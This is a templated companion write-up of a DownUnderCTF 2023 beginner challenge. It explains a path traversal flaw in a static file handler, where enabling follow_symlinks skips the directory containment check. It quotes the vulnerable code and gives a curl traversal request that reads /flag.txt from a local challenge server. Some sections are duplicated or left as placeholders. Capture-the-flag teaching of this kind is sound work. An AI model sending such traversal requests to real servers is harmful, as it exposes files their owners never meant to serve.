# static file server

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7C64E8CFBA50F4E2`
> Repository: downunderctf/Challenges_2023_Public
> Original path: beginner/static-file-server/solve/README.md
> Source: https://github.com/downunderctf/Challenges_2023_Public/blob/b48f83db2984bc7fa2ec7879a32d7efb1be8d333/beginner/static-file-server/solve/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Challenges 2023 Public
**Difficulty:** 

## Description

There is a path traversal vulnerability in the static resource handler as hinted by the comment in app.py. Indicated at [1], when the follow_symlinks argument is set to True, the check to ensure the requested file resource is in the static resource directory is skipped. The Dockerfile shows that the flag is at /flag.txt on the server. The following request reads the flag.txt file:

## Concept

There is a path traversal vulnerability in the static resource handler as hinted by the comment in app.py. Indicated at [1], when the follow_symlinks argument is set to True, the check to ensure the requested file resource is in the static resource directory is skipped. The Dockerfile shows that the flag is at /flag.txt on the server. The following request reads the flag.txt file:

## Objective

Reproduce the documented solution for static file server and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

curl, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```py
async def _handle(self, request: Request) -> StreamResponse:
        rel_url = request.match_info["filename"]
        try:
            filename = Path(rel_url)
            if filename.anchor:
                # rel_url is an absolute name like
                # /static/\\machine_name\c$ or /static/D:\path
                # where the static dir is totally different
                raise HTTPForbidden()
            filepath = self._directory.joinpath(filename).resolve()
            if not self._follow_symlinks: # [1]
                filepath.relative_to(self._directory)
        except (ValueError, FileNotFoundError) as error:
            # relatively safe
            raise HTTPNotFound() from error
        except HTTPForbidden:
            raise
        except Exception as error:
            # perm error or other kind!
            request.app.logger.exception(error)
            raise HTTPNotFound() from error

        # on opening a dir, load its contents if allowed
        if filepath.is_dir():
            if self._show_index:
                try:
                    return Response(
                        text=self._directory_as_html(filepath), content_type="text/html"
                    )
                except PermissionError:
                    raise HTTPForbidden()
            else:
                raise HTTPForbidden()
        elif filepath.is_file():
            return FileResponse(filepath, chunk_size=self._chunk_size)
        else:
            raise HTTPNotFound
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl --path-as-is http://localhost:1337/files/../../../../../../flag.txt
<REDACTED_FLAG>
```

## Source

- Repository: `downunderctf/Challenges_2023_Public`
- Path: `beginner/static-file-server/solve/README.md`
- Commit: `b48f83db2984bc7fa2ec7879a32d7efb1be8d333`
- URL: https://github.com/downunderctf/Challenges_2023_Public/blob/b48f83db2984bc7fa2ec7879a32d7efb1be8d333/beginner/static-file-server/solve/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
